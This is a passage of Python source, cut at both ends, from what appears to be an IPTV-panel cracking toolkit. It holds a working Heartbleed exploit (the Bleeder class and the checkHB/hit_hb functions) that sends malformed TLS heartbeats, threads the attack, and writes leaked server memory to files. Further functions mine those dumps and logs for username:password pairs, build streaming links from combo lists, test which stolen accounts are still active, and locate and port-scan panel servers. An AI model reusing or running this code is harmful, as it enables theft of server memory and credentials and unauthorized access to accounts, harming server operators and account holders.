        most_common_types[domain] = most_common_type

    return most_common_types

def get_combo_folder_path():
    if platform.system() == "Darwin" and "iOS" in platform.platform():
        
        combo_folder = os.path.join(os.path.expanduser("~"), "Documents")
    elif os.name == "posix":
        
        combo_folder = "/sdcard/combo"
    elif os.name == "nt":
        
        combo_folder = "./combo"
    else:
        
        combo_folder = "./combo"
    
    
    os.makedirs(combo_folder, exist_ok=True)
    
    return combo_folder


def extract_base_urls_option():
    combo_folder = get_combo_folder_path()
    txt_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    if not txt_files:
        print_color_message("No .txt files found in the combo folder.", COLOR_RED)
        return

    print_color_message("Select the file containing URLs:", COLOR_GREEN)
    for i, file in enumerate(txt_files, 1):
        print(f"{COLOR_YELLOW}{i}. {COLOR_RESET}{COLOR_BLUE}{file}{COLOR_RESET}")
    
    choice = input(f"{COLOR_GREEN}Enter the file number: ")
    try:
        choice = int(choice)
        if 1 <= choice <= len(txt_files):
            selected_file = os.path.join(combo_folder, txt_files[choice - 1])
            output_file = os.path.join(combo_folder, 'm3u_base_urls.txt')
            unique_base_urls = extract_unique_base_urls(selected_file)
            save_unique_base_urls(unique_base_urls, output_file)
            print()
            print_color_message(f"Unique base URLs extracted from '{selected_file}' and saved to '{output_file}'.", COLOR_CYAN)
        else:
            print_color_message("Invalid choice. Please enter a number within the range.", COLOR_RED)
    except ValueError:
        print_color_message("Invalid input. Please enter a number.", COLOR_RED)


def extract_m3u_option():
    combo_folder = get_combo_folder_path()
    txt_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    
    if not txt_files:
        print_color_message("No .txt files found in the combo folder.", COLOR_RED)
        return
    
    print(f"{COLOR_GREEN}Select the file containing URLs:{COLOR_RESET}")
    for i, file in enumerate(txt_files, 1):
        print(f"{COLOR_YELLOW}{i}. {COLOR_RESET}{COLOR_BLUE}{file}{COLOR_RESET}")

    
    choice = input(f"{COLOR_GREEN}Enter the number of the file: ")
    try:
        choice = int(choice)
        if 1 <= choice <= len(txt_files):
            input_file = os.path.join(combo_folder, txt_files[choice - 1])
            output_dir = combo_folder
            os.makedirs(output_dir, exist_ok=True)
            m3u_urls = extract_m3u_urls_from_file(input_file)
            output_file = os.path.join(output_dir, 'm3u_playlists.txt')
            save_m3u_urls_to_file(m3u_urls, output_file)
            print()
            print_color_message(f"M3U URLs extracted from '{input_file}' and saved to '{output_file}'.", COLOR_CYAN)
        else:
            print_color_message(f"Invalid choice. Please enter a number within the range.", COLOR_RED)
            return
    except ValueError:
        print_color_message(f"Invalid input. Please enter a number.", COLOR_RED)
        return

def get_cipher_bytes():
    block = b''
    for id, name in ciphers:
        block += struct.pack('>H', id)
    return block


def hexdump(s):
    for b in range(0, len(s), 16):
        lin = [c for c in s[b:b + 16]]
        hxdat = ' '.join('%02X' % c for c in lin)
        pdat = ''.join((chr(c) if 32 <= c <= 126 else '.' ) for c in lin)
        print('  %04x: %-48s %s' % (b, hxdat, pdat))
    print()


def recv_until(s, match, timeout, maxlength=4096):
    endtime = time.time() + timeout
    rdata = b''
    remain = maxlength
    found = False
    while remain > 0:
        rtime = endtime - time.time()
        if rtime < 0:
            if len(rdata) > 0:
                break
            return False, None
        r, w, e = select.select([s], [], [], timeout)
        if s in r:
            data = s.recv(remain)
            if not data:
                break
            rdata += data
            if match in rdata:
                found = True
                break
            remain -= len(data)
    return found, rdata

def recv_len(s, length, timeout):
    endtime = time.time() + timeout
    rdata = b''
    remain = length
    while remain > 0:
        rtime = endtime - time.time()
        if rtime < 0:
            if len(rdata) > 0:
                break
            return None
        r, w, e = select.select([s], [], [], timeout)
        if s in r:
            data = s.recv(remain)
            if not data:
                break
            rdata += data
            remain -= len(data)
    return rdata


def recv_tlsrecord(s, verbose, timeout):
    hdr = recv_len(s, 5, timeout)
    if hdr is None:
        if verbose:
            print('Error: Unexpected EOF receiving record header - server closed connection', file=sys.stderr)
        return None, None, None
    try:
        typ, ver, ln = struct.unpack('>BHH', hdr)
    except Exception:
        if verbose:
            print('Error: Invalid TLS response record received', file=sys.stderr)
        return None, None, None
    pay = recv_len(s, ln, timeout)
    if pay is None:
        if verbose:
            print('Error: Unexpected EOF receiving record payload - server closed connection', file=sys.stderr)
        return None, None, None
    if verbose:
        print('Received message: type = %d, ver = %04x, length = %d' % (typ, ver, len(pay)), file=sys.stderr)
    return typ, ver, pay

def make_heartbeat(version, heartbeat_length, payload_length=0):
    record_length = struct.pack('>H', 3 + payload_length)
    version = struct.pack('>B', version)
    heartbeat_length = struct.pack('>H', heartbeat_length)
    payload = b''
    if payload_length > 0:
        payload = bytes(random.getrandbits(8) for i in range(payload_length))
    return b'\x18\x03' + version + record_length + b'\x01' + heartbeat_length + payload

def loopsend_hb(s, version, length, loops, verbose=False):
    length = min(MAX_LENGTH, length)
    hb = make_heartbeat(version, length)
    all_data = b''
    try:
        for i in range(loops):
            s.send(hb)
            block = s.recv(0xFFFF + 5)
            if block is None or len(block) == 0: break
            all_data += block
    except:
        pass
    return len(all_data) > 24, all_data

def send_hb(s, version, length, timeout, unobtrusive):
    heartbeat_length = min(MAX_LENGTH, length)
    payload_length = 0
    if unobtrusive:
        payload_length = heartbeat_length - 1
    hb = make_heartbeat(version, heartbeat_length, payload_length)
    all_data = b''
    try:
        s.send(hb)
        data = recv_len(s, 65540, timeout)
        if data is not None and len(data) > 0:
            all_data += data
    except Exception:
        pass
    return len(all_data) > 24 + payload_length, all_data


class Bleeder(object):
    def __init__(self, length, ip, port, starttls=False, loops=1, verbose=False, timeout=2.5, unobtrusive=False, smtp_hostname=None):
        self.length = length
        self.ip = ip
        self.port = port
        self.starttls = starttls
        self.loops = loops
        self.verbose = verbose
        self.timeout = timeout
        if smtp_hostname is None:
            smtp_hostname = 'starttlstest'
        self.unobtrusive = unobtrusive
        self.smtp_hostname = smtp_hostname
        self.cipher = None
        self.bytes_received = 0
        self.start_time = time.time()

    def bleed(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(self.timeout)
            s.connect((self.ip, self.port))
            if self.starttls and not self.init_starttls(s, self.smtp_hostname, self.verbose, self.timeout):
                return False, None
            if self.cipher is None:
                cipherbytes = get_cipher_bytes()
            else:
                cipherbytes = self.cipher
            cipherbytes = struct.pack('>H', len(cipherbytes)) + cipherbytes
            record_length = struct.pack('>H', CLIENTHELLO_BASE_LENGTH + len(cipherbytes))
            msg_length = struct.pack('>I', CLIENTHELLO_BASE_LENGTH - 4 + len(cipherbytes))[1:]
            clienthello = b''.join([
                b'\x16\x03\x02', record_length, b'\x01', msg_length,
                b'\x03\x02\x53\x43\x5b\x90\x9d\x9b\x72\x0b\xbc\x0c\xbc\x2b',
                b'\x92\xa8\x48\x97\xcf\xbd\x39\x04\xcc\x16\x0a\x85\x03\x90',
                b'\x9f\x77\x04\x33\xd4\xde\x00', cipherbytes,
                b'\x01\x00\x00\x49\x00\x0b\x00\x04\x03\x00\x01\x02\x00\x0a',
                b'\x00\x34\x00\x32\x00\x0e\x00\x0d\x00\x19\x00\x0b\x00\x0c',
                b'\x00\x18\x00\x09\x00\x0a\x00\x16\x00\x17\x00\x08\x00\x06',
                b'\x00\x07\x00\x14\x00\x15\x00\x04\x00\x05\x00\x12\x00\x13',
                b'\x00\x01\x00\x02\x00\x03\x00\x0f\x00\x10\x00\x11\x00\x23',
                b'\x00\x00\x00\x0f\x00\x01\x01'
            ])
            if self.verbose:
                print('Sending ClientHello: %d bytes' % len(clienthello))
            s.send(clienthello)

            while True:
                typ, ver, pay = recv_tlsrecord(s, self.verbose, self.timeout)
                if typ is None:
                    return False, None
                if typ == 22 and pay[0] == 0x02:
                    if self.cipher is None:
                        cipher_offset = 39
                        self.cipher = pay[cipher_offset:cipher_offset + 2]
                        if self.verbose:
                            print('Cipher: %s' % binascii.hexlify(self.cipher).decode('ascii').upper())
                if typ == 22 and pay[0] == 0x0E:
                    break
            if self.loops <= 1:
                vulnerable, data = send_hb(s, ver & 0x00FF, self.length, self.timeout, self.unobtrusive)
            else:
                vulnerable, data = loopsend_hb(s, ver & 0x00FF, self.length, self.loops, verbose=self.verbose)
            if vulnerable:
                self.bytes_received += len(data)
            return vulnerable, data
        except Exception as e:
            print(e, file=sys.stderr)
            return False, None
        finally:
            s.close()

    def get_bps(self):
        return 8 * self.bytes_received / (time.time() - self.start_time)

def combo_predictor_option():
    combo_folder = get_combo_folder_path()
    txt_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    
    if not txt_files:
        print_color_message(f"No .txt files found in the combo folder.", COLOR_RED)
        return
    
    print(f"{COLOR_GREEN}Select the file containing URLs:{COLOR_RESET}")
    for i, file in enumerate(txt_files, 1):
        print(f"{COLOR_YELLOW}{i}. {COLOR_RESET}{COLOR_BLUE}{file}{COLOR_RESET}")
    
    choice = input(f"{COLOR_GREEN}Enter the number of the file: ")
    try:
        choice = int(choice)
        if 1 <= choice <= len(txt_files):
            urls_file = os.path.join(combo_folder, txt_files[choice - 1])
            with open(urls_file, 'r', encoding='utf-8') as f:
                urls = f.read().splitlines()
            most_common_types = predict_most_common_user_pass_type(urls)
            output_file = os.path.join(combo_folder, 'combo_type.txt')
            with open(output_file, 'a+') as f:
                existing_urls = set(f.read().splitlines())
                for domain, user_pass_type in most_common_types.items():
                    result_line = f"Example user pass type for {domain}: {user_pass_type}\n"
                    if result_line.strip() not in existing_urls:
                        f.write(result_line)
            print()
            print_color_message(f"Results saved to: " + output_file, COLOR_CYAN)
        else:
            print_color_message(f"Invalid choice. Please enter a number within the range.", COLOR_RED)
            return
    except ValueError:
        print_color_message(f"Invalid input. Please enter a number.", COLOR_RED)
        return

def get_combo_folder_path():
    combo_folder = os.path.join(os.getcwd(), "combo")
    os.makedirs(combo_folder, exist_ok=True)
    return combo_folder

def generate_m3u_files():
    combo_folder = get_combo_folder_path()
    print()

    base_link = input(f"{COLOR_GREEN}Enter the panel url (example.com:80): ").strip()
    if not base_link:
        print(f"{COLOR_RED}Base link cannot be empty.{COLOR_RESET}")
        return

    
    if not base_link.startswith("http://") and not base_link.startswith("https://"):
        base_link = f"http://{base_link}"

    check_api = input(f"{COLOR_GREEN}Do you want to check the API for live categories? (Y/N): ").strip().upper()
    if check_api not in ["Y", "N"]:
        print(f"{COLOR_RED}Invalid input. Please enter Y or N.{COLOR_RESET}")
        return

    files = os.listdir(combo_folder)
    txt_files = [file for file in files if file.endswith(".txt")]

    if not txt_files:
        print(f"{COLOR_YELLOW}No .txt files found in the combo folder.{COLOR_RESET}")
        return

    print(f"{COLOR_GREEN}Select the file containing user:pass pairs:{COLOR_RESET}")
    for i, file in enumerate(txt_files, 1):
        print(f"{COLOR_YELLOW}{i}. {COLOR_RESET}{COLOR_BLUE}{file}{COLOR_RESET}")

    while True:
        try:
            choice = int(input(f"{COLOR_GREEN}Enter the file number: {COLOR_RESET}"))
            if 1 <= choice <= len(txt_files):
                data_file_name = txt_files[choice - 1]
                break
            else:
                print(f"{COLOR_RED}Invalid choice. Please enter a number within the range.{COLOR_RESET}")
        except ValueError:
            print(f"{COLOR_RED}Invalid input. Please enter a number.{COLOR_RESET}")

    output_file_name = input(f"{COLOR_GREEN}Enter the output filename: ").strip()
    if not output_file_name.endswith(".txt"):
        output_file_name += ".txt"

    output_path = os.path.join(combo_folder, output_file_name)
    if os.path.exists(output_path):
        overwrite = input(f"{COLOR_RED}File '{output_file_name}' already exists. Overwrite? (Y/N): {COLOR_RESET}").strip().upper()
        if overwrite != "Y":
            print(f"{COLOR_RED}Operation canceled by the user.{COLOR_RESET}")
            return

    data_file_path = os.path.join(combo_folder, data_file_name)
    entries = []

    with open(data_file_path, "r", encoding="utf-8") as file:
        for line in file:
            try:
                entry_username, entry_password = line.strip().split(":")
                url_with_params = f"{base_link}/get.php?username={entry_username}&password={entry_password}&type=m3u_plus"
                formatted_entry = get_formatted_entry(base_link, entry_username, entry_password, url_with_params, check_api)
                entries.append(formatted_entry)
            except ValueError:
                continue

    with open(output_path, "w", encoding="utf-8") as file:
        file.write("\n".join(entries))

    print(f"{COLOR_GREEN}M3U file generated and saved at: {output_path}{COLOR_RESET}")
    
def make_worker(bleeder, output):
    def inner(i):
        while True:
            vulnerable, data = bleeder.bleed()
            if output is not None and data is not None:
                with open(output, 'a+b') as out_file:
                    out_file.write(data)
                print('Writing data dump to:', output)
            if not vulnerable:
                break
    return inner

def bleed_main():
    input_str = input("\nEnter the IP address and port (format: IP:PORT): ")
    IP_ADDRESS, PORT_NUMBER = input_str.split(":")
    PORT_NUMBER = int(PORT_NUMBER)

    PAYLOAD_SIZE = 0xF000
    OUTPUT_DIR = get_combo_folder_path()
    if not os.path.exists(OUTPUT_DIR):
        os.makedirs(OUTPUT_DIR)
    OUTPUT_FILE = os.path.join(OUTPUT_DIR, f"{IP_ADDRESS}_{PORT_NUMBER}.txt")
    THREADS = 50
    LOOPS = 100

    bleeder = Bleeder(
        length=PAYLOAD_SIZE,
        ip=IP_ADDRESS,
        port=PORT_NUMBER,
        loops=LOOPS
    )

    signal.signal(signal.SIGINT, lambda s, f: sys.exit())
    pool = Pool(THREADS)
    for i in range(THREADS):
        pool.apply_async(make_worker(bleeder, OUTPUT_FILE), [i])
    while True:
        print(f"{COLOR_GREEN}[{datetime.datetime.now().strftime('%Y/%m/%d %H:%M:%S')}] Transfer Rate: {bleeder.get_bps() / 1024.0} kbps{COLOR_RESET}")
        time.sleep(10)
    return 0

def get_formatted_entry(base_link, entry_username, entry_password, url_with_params, check_api):
    formatted_entry = (
        f"╭─➤ WhiteHat✍\n"
        f"├○ ðﾟﾟﾢ Host: {base_link}\n"
        f"├○ ðﾟﾟﾢ User: {entry_username}\n"
        f"├○ ðﾟﾟﾢ Pass: {entry_password}\n"
        f"╰─➤ m3u_link\n"
        f"ðﾟﾔﾗ {url_with_params}\n"
    )
    if check_api == "Y":
        categories = get_categories(base_link, entry_username, entry_password)
        if categories:
            formatted_entry += "\nðﾟﾟﾢ ðﾟﾄﾲðﾟﾄﾰðﾟﾅﾃðﾟﾄﾴðﾟﾄﾶðﾟﾄﾾðﾟﾅﾁðﾟﾄﾸðﾟﾄﾴðﾟﾅﾂ\n"
            formatted_entry += "├─ ðﾟﾔﾸ ( «☆» " + " «☆» ".join(categories) + " «☆» )\n"
        
        time.sleep(0.5)
        
    return formatted_entry

def get_categories(base_link, entry_username, entry_password):
    try:
        url = f"{base_link}/player_api.php?username={entry_username}&password={entry_password}&action=get_live_categories"
        response = requests.get(url, timeout=5)
        if response.status_code == 200:
            return [category['category_name'] for category in response.json()]
        else:
            print(f"{COLOR_YELLOW}API response error: {response.status_code} - Skipping categories.{COLOR_RESET}")
            return []
    except requests.exceptions.Timeout:
        print(f"{COLOR_RED}API connection timed out after 5 seconds - Skipping categories.{COLOR_RESET}")
        return []
    except requests.exceptions.RequestException as e:
        print(f"{COLOR_RED}Error connecting to API: {e} - Skipping categories.{COLOR_RESET}")
        return []

def extract_user_pass_from_m3u_playlist(input_file, output_file):
    user_pass_pairs = set()
    try:
        with open(input_file, 'r', encoding='utf-8') as f:
            for line in f:
                match = re.search(r'username=([^&]*)&password=([^&]*)', line)
                if match:
                    username = match.group(1)
                    password = match.group(2)
                    user_pass_pairs.add(f"{username.strip()}:{password.strip()}")
    except Exception as e:
        print(f"Error occurred while reading file: {e}")

    existing_pairs = set()
    if os.path.exists(output_file):
        try:
            with open(output_file, 'r', encoding='utf-8') as f_existing:
                for line in f_existing:
                    existing_pairs.add(line.strip())
        except Exception as e:
            print(f"Error occurred while reading existing pairs: {e}")

    try:
        with open(output_file, 'a', encoding='utf-8') as f:
            first_pair_written = False
            for pair in user_pass_pairs:
                if pair not in existing_pairs:
                    if first_pair_written:
                        f.write('\n')
                    else:
                        first_pair_written = True
                    f.write(pair)
                    existing_pairs.add(pair)
    except Exception as e:
        print(f"Error occurred while writing to file: {e}")

    return user_pass_pairs



def extract_user_pass_from_m3u_playlist_option():
    combo_folder = get_combo_folder_path()
    txt_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    
    if not txt_files:
        print("No .txt files found in the combo folder.")
        return
    
    print("Select the M3U playlist file:")
    for i, file in enumerate(txt_files, 1):
        print(f"{COLOR_RED}{i}.{COLOR_RESET} {COLOR_BLUE}{file}")
    
    choice = input("Enter the number of the file: ")
    try:
        choice = int(choice)
        if 1 <= choice <= len(txt_files):
            input_file = os.path.join(combo_folder, txt_files[choice - 1])
            use_custom_name = input("Do you want to name the output file? (Y/N): ").upper()
            if use_custom_name == "Y":
                custom_output_name = input("Enter the name for the output file (without extension): ")
                output_file = os.path.join(combo_folder, f"{custom_output_name}.txt")
            else:
                output_file = os.path.join(combo_folder, 'user_pass.txt')
            user_pass_pairs = extract_user_pass_from_m3u_playlist(input_file, output_file)
            print()
            print(f"Usernames and passwords extracted from '{input_file}' and saved to '{output_file}'.")
        else:
            print("Invalid choice. Please enter a number within the range.")
            return
    except ValueError:
        print("Invalid input. Please enter a number.")
        return

def check_active_status_option():
    combo_folder = get_combo_folder_path()
    txt_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    
    if not txt_files:
        print_color_message(f"No .txt files found in the combo folder.", COLOR_RED)
        return
    
    print(f"{COLOR_GREEN}Select the file containing URLs:{COLOR_RESET}")
    for i, file in enumerate(txt_files, 1):
        print(f"{COLOR_YELLOW}{i}. {COLOR_RESET} {COLOR_BLUE}{file}")
    
    choice = input(f"{COLOR_GREEN}Enter the file number: ")
    try:
        choice = int(choice)
        if 1 <= choice <= len(txt_files):
            file_path = os.path.join(combo_folder, txt_files[choice - 1])
            try:
                with open(file_path, 'r') as file:
                    urls = file.readlines()
            except FileNotFoundError:
                print_color_message(f"File '{file_path}' not found. Please make sure the file exists at the specified path.", COLOR_RED)
                return
                
            active_urls = set()
            error_urls = set()

            def process_url(url):
                url = url.strip()
                parsed_url = urlparse(url)
                query_params = parse_qs(parsed_url.query)
                full_url = parsed_url.scheme + "://" + parsed_url.netloc
                user = query_params['username'][0]
                pas = query_params['password'][0]

                link = f"{full_url}/player_api.php?username={user}&password={pas}&type=m3u"
                try:
                    res = requests.get(link, timeout=3, verify=False)
                    veri = str(res.text)
                    if 'username' in veri:
                        status = veri.split('status":')[1].split(',')[0].replace('"', "")
                        if status == 'Active':
                            active_urls.add(url)
                            print(f'{COLOR_GREEN}{url} is ACTIVE{COLOR_RESET}')
                        else:
                            print(f'{COLOR_YELLOW}{url} is NOT ACTIVE{COLOR_RESET}')
                    else:
                        print(f'{COLOR_YELLOW}{url} is NOT ACTIVE{COLOR_RESET}')
                except requests.exceptions.RequestException as e:
                    print(f'{COLOR_RED}Error processing {url}: Connection error{COLOR_RESET}')
                    error_urls.add(url)

            with ThreadPoolExecutor(max_workers=8) as executor:
                executor.map(process_url, urls)

            if active_urls:
                active_file_name = "active_m3us.txt"
                active_file_path = os.path.join(combo_folder, active_file_name)
                with open(active_file_path, 'a') as active_file:
                    for active_url in active_urls:
                        active_file.write(active_url + '\n')
                print()
                print_color_message(f"Active M3U URLs saved to '{active_file_path}'.", COLOR_CYAN)
            else:
                print_color_message(f"No active M3U URLs found.", COLOR_RED)
                
            if error_urls:
                error_file_name = "error_m3us.txt"
                error_file_path = os.path.join(combo_folder, error_file_name)
                with open(error_file_path, 'a') as error_file:
                    for error_url in error_urls:
                        error_file.write(error_url + '\n')
                print()
                print_color_message(f"URLs with connection errors saved to '{error_file_path}'.", COLOR_YELLOW)
                
        else:
            print_color_message(f"Invalid choice. Please enter a number within the range.", COLOR_RED)
    except ValueError:
        print_color_message(f"Invalid input. Please enter a number.", COLOR_RED)

import shutil

def extract_user_pass_from_line(line):
    user_pass_pairs = set()

   
    patterns = [
        r'.phpusername=([^&]*)&password=([^&]*)',
        r'QUERY_STRINGusername=([^&]*)&password=([^&]*)',
        r'GET /live/([^/]*)/([^/]*)/',
        r'GET /((?!hlsr)[^/]+)/([^/]+)/',
        r'/live/([^/]+)/([^/]+)/',
        r'GET /series/([^/]+)/([^/]+)/',
        r'/series/([^/]+)/([^/]+)/',
        r'&username=([^&]*)&password=([^&]*)',
        r'GET /movie/([^/]+)/([^/]+)/',
        r'/movie/([^/]+)/([^/]+)/',
        r'=(?:/([^/]+)/([^/]+)/)',
    ]

    excluded_usernames = {"live", "series", "movie"}

    
    for pattern in patterns:
        matches = re.findall(pattern, line)
        for match in matches:
            username, password = match
            if username not in excluded_usernames:
                user_pass_pairs.add(f"{username}:{password}")

    return user_pass_pairs


def save_user_pass_to_file(user_pass_pairs, output_file_path):
    with open(output_file_path, 'w', encoding='utf-8') as f:
        for pair in sorted(user_pass_pairs):
            try:
                username, password = pair.split(":", 1)
                
                if not all(c.isprintable() for c in username) or not all(c.isprintable() for c in password):
                    continue
                f.write(pair + '\n')
            except ValueError:
                continue


def extract_user_pass_option():
    combo_folder = get_combo_folder_path()
    dump_files = [file for file in os.listdir(combo_folder) if file.endswith(".txt")]

    if not dump_files:
        print("No files ending with '.txt' found in the combo folder.")
        return

    print("Select a text file to process:")
    for i, file in enumerate(dump_files, 1):
        print(f"{COLOR_RED}{i}.{COLOR_RESET}{COLOR_BLUE}{file}")

    try:
        choice = input("Enter the number of the file: ")
        if not choice.isdigit():
            print("Invalid input. Please enter a valid number.")
            return

        choice = int(choice)
        if 1 <= choice <= len(dump_files):
            selected_file = dump_files[choice - 1]
            input_file_path = os.path.join(combo_folder, selected_file)
            output_file_name = selected_file.replace(".txt", "@m3u.txt")
            output_file_path = os.path.join(combo_folder, output_file_name)

            print(f"Processing '{selected_file}' from '{combo_folder}'")

            user_pass_pairs = set()

            
            with open(input_file_path, 'r', encoding='latin-1', errors='ignore') as f:
                for line in f:
                    extracted_pairs = extract_user_pass_from_line(line)
                    user_pass_pairs.update(extracted_pairs)

            
            save_user_pass_to_file(user_pass_pairs, output_file_path)

            print(f"\nUsernames and passwords extracted from '{selected_file}' and saved to '{output_file_path}'.")
        else:
            print("Invalid choice. Please select a valid file number.")
    except Exception as e:
        print(f"An error occurred: {e}")


hello = """
    16 03 02 00  dc 01 00 00 d8 03 02 53
    43 5b 90 9d 9b 72 0b bc  0c bc 2b 92 a8 48 97 cf
    bd 39 04 cc 16 0a 85 03  90 9f 77 04 33 d4 de 00
    00 66 c0 14 c0 0a c0 22  c0 21 00 39 00 38 00 88
    00 87 c0 0f c0 05 00 35  00 84 c0 12 c0 08 c0 1c
    c0 1b 00 16 00 13 c0 0d  c0 03 00 0a c0 13 c0 09
    c0 1f c0 1e 00 33 00 32  00 9a 00 99 00 45 00 44
    c0 0e c0 04 00 2f 00 96  00 41 c0 11 c0 07 c0 0c
    c0 02 00 05 00 04 00 15  00 12 00 09 00 14 00 11
    00 08 00 06 00 03 00 ff  01 00 00 49 00 0b 00 04
    03 00 01 02 00 0a 00 34  00 32 00 0e 00 0d 00 19
    00 0b 00 0c 00 18 00 09  00 0a 00 16 00 17 00 08
    00 06 00 07 00 14 00 15  00 04 00 05 00 12 00 13
    00 01 00 02 00 03 00 0f  00 10 00 11 00 23 00 00
    00 0f 00 01 01                                  
    """

hb = """ 
        18 03 02 00 03
        01 40 00
        """

class ServerFinder:
    def __init__(self):
        self.req = requests
        self.listHeaders = {'Accept': '*/*', 'Accept-Language': 'de', 'User-Agent': 'VLC/3.0.18 LibVLC/3.0.18',
                            'Range': 'bytes=0'}
        self.host = ""
        self.port = ""
        self.scheme = ""
        self.last_print_time = 0

    def ext_channelFromM3U(self, m3ulink: str) -> list:
        channelLinks = []
        try:
            m3u8_obj = self.req.get(m3ulink, headers=self.listHeaders)
            m3u8_obj.raise_for_status()
            channelLinks = [line.strip() for line in m3u8_obj.text.splitlines() if line.strip() and not line.startswith('#')]
        except requests.exceptions.RequestException:
            print()
            print_color_message(f"Error retrieving M3U. Please check the input URL or network connection.", COLOR_RED)
        finally:
            return channelLinks

    def ext_ServerFromCh(self, channel: str) -> str:
        try:
            resp = self.req.get(url=channel, stream=True, headers=self.listHeaders, allow_redirects=False, timeout=8)
            resp.raise_for_status()
            if 'Location' in resp.headers:
                data = urlparse(resp.headers["Location"])
                self.host = data.hostname
                self.port = data.port
                self.scheme = data.scheme
            else:
                data = urlparse(channel)
                self.host = data.hostname
                self.port = data.port
                self.scheme = data.scheme
        except requests.exceptions.RequestException:
            pass
        return str(self.host)

    def fingerprint_ip(self, ip_address: str) -> dict:
        url = "https://www.ipfingerprints.com/scripts/getPortScanner.php"
        data = {
            "ip": ip_address,
            "submit": "Search"
        }
        try:
            response = self.req.post(url, headers=self.listHeaders, data=data)
            response.raise_for_status()
            return response.json()
        except requests.exceptions.RequestException:
            pass
        return {}

    def getServerIP(self, m3ulink: str, timeout: int = 16) -> set:
        channel_urls = self.ext_channelFromM3U(m3ulink)
        if not channel_urls:
            print_color_message(f"No channel URLs found in the M3U file.", COLOR_CYAN)
            return set()

        server_ips = set()
        processed_channels = set()

        start_time = time.time()
        last_unique_ip_time = start_time

        found_ip = False

        with concurrent.futures.ThreadPoolExecutor() as executor:
            for channel_url in channel_urls:
                try:
                    if time.time() - last_unique_ip_time > timeout:
                        if not found_ip:
                            print()
                            print_color_message(f"Could not retrieve IP address for: {m3ulink}", COLOR_RED)
                        else:
                            print()
                            print_color_message(f"Processing IPs...", COLOR_GREEN)
                        return server_ips

                    if channel_url not in processed_channels:
                        ip_address = self.ext_ServerFromCh(channel_url)
                        if ip_address:
                            if ip_address not in server_ips:
                                server_ips.add(ip_address)
                                print("IP Address:", ip_address)
                                last_unique_ip_time = time.time()
                                found_ip = True
                        processed_channels.add(channel_url)

                except Exception:
                    pass

        if not found_ip:
            print_color_message(f"Could not retrieve IP address for: {m3ulink}", COLOR_RED)
        print()
        print_color_message(f"Processing completed.", COLOR_YELLOW)
        return server_ips


def port_worker(ip, port, debug):
    if isPortOpen(ip, port):
        return ip, port


def isPortOpen(ip, port, timeout=2):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(timeout)

    try:
        sock.connect((ip, port))
        return True
    except:
        return False
    finally:
        sock.close()
debug = False

def hit_hb(s, _url, _port):
    data = decodeStringToHEX(hb)
    s.send(data)
    while True:
        typ, ver, pay = recvmsg(s)
        if typ is None:
            print("\t\tNo HB response received, server likely not vulnerable")
            return False
        if typ == 24:
            if debug:
                print("\t\tReceived HB response:")
            if debug:
                hexdump(pay)
            if len(pay) > 3:
                puerto = str(_port)
                cadena = (
                    Fore.GREEN
                    + "\t\t\tServer is vulnerable!-->"
                    + _url
                    + ":"
                    + puerto
                    + Fore.RESET
                )
                print(cadena)
            else:
                print(
                    "\t\tServer processed malformed data-hello-, but did not return any extra data."
                )
            return True
        if typ == 21:
            print("\t\tReceived alert:")
            if debug:
                hexdump(pay)
            print("\t\tServer returned error, likely not vulnerable")
            return False

def recvall(s, length, timeout=5):
    endtime = time.time() + timeout
    rdata = b""
    try:
        remain = length
        while remain > 0:
            rtime = endtime - time.time()
            if rtime < 0:
                return None
            r, w, e = select.select([s], [], [], 5)
            if s in r:
                data = s.recv(remain)
                if not data:
                    return None
                rdata += data
                remain -= len(data)
        return rdata
    except Exception as errp:
        if debug:
            print("recvall error reading socket data", errp)
        return None

def recvmsg(s):
    hdr = recvall(s, 5)
    if hdr is None:
        if debug:
            print("HDR Unexpected EOF receiving record header - server closed connection")
        return None, None, None
    
    if not hdr:
        return None, None, None
    
    typ, ver, ln = struct.unpack(">BHH", hdr)
    if ln == 0:
        return None, None, None

    pay = recvall(s, ln, 10)
    if pay is None:
        if debug:
            print("\t\tpayload Unexpected EOF receiving record payload - server closed connection")
        return None, None, None
    return typ, ver, pay

def decodeStringToHEX(entrada):
    decode_hex = codecs.getdecoder("hex_codec")
    return decode_hex(entrada.replace(" ", "").replace("\n", ""))[0]

def hexdump(s):
    for b in range(0, len(s), 16):
        lin = [c for c in s[b: b + 16]]
        hxdat = ' '.join('%02X' % c for c in lin)
        pdat = ''.join(chr(c) if 32 <= c <= 126 else '' for c in lin)
        print('  %04x: %-48s %s' % (b, hxdat, pdat))

def checkHB(_url, port, hello, debug):
    my_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if debug:
        cadena = (
            Fore.YELLOW
            + "Checking vulnerability:"
            + _url
            + " Port:"
            + str(port)
            + Fore.RESET
        )
        print(cadena)
    try:
        my_socket.connect((_url, port))
        if debug:
            print("\t\tSending Client Hello...")
        sys.stdout.flush()
        my_socket.send(decodeStringToHEX(hello))
        if debug:
            print("\t\tWaiting for Server Hello...")
        sys.stdout.flush()
        _continue = True
        while _continue:
            typ, ver, pay = recvmsg(my_socket)
            if typ != None:
                if debug:
                    print(
                        "Received message: type = {}, version = {}".format(
                            typ, hex(ver)
                        )
                    )
                    print("Verifying HB pay", pay, " pos 0:", pay[0], "--->", 0x0E)
                time.sleep(1)
                if typ == 22 and pay[0] == 0x0E:
                    if debug:
                        print("Sending heartbeat request...")
                    sys.stdout.flush()
                    hb = """ 
                        18 03 02 00 03
                        01 40 00
                        """
                    data = decodeStringToHEX(hb)
                    my_socket.send(data)
                    if hit_hb(my_socket, _url, port):
                        my_socket.close()
                        return True
            else:
                my_socket.close()
                if debug:
                    print("\t\tServer closed connection without sending Server Hello.")
                _continue = False
    except Exception as errp:
        my_socket.close()
        if debug:
            print("checkHB Error:", errp)
            traceback.print_stack()
            traceback.print_exc()
        return False
        
def extract_info_from_url(url):
    parsed_url = urlparse(url)
    server_address = parsed_url.netloc
    if ":" in server_address:
        server1, port1 = server_address.split(":")
    else:
        server1 = server_address
        port1 = "80"
    query_params = parse_qs(parsed_url.query)
    username = query_params.get("username", [""])[0]
    password = query_params.get("password", [""])[0]
    return server1, port1, username, password
        
def option_9():
    combo_folder = get_combo_folder_path()
    print()
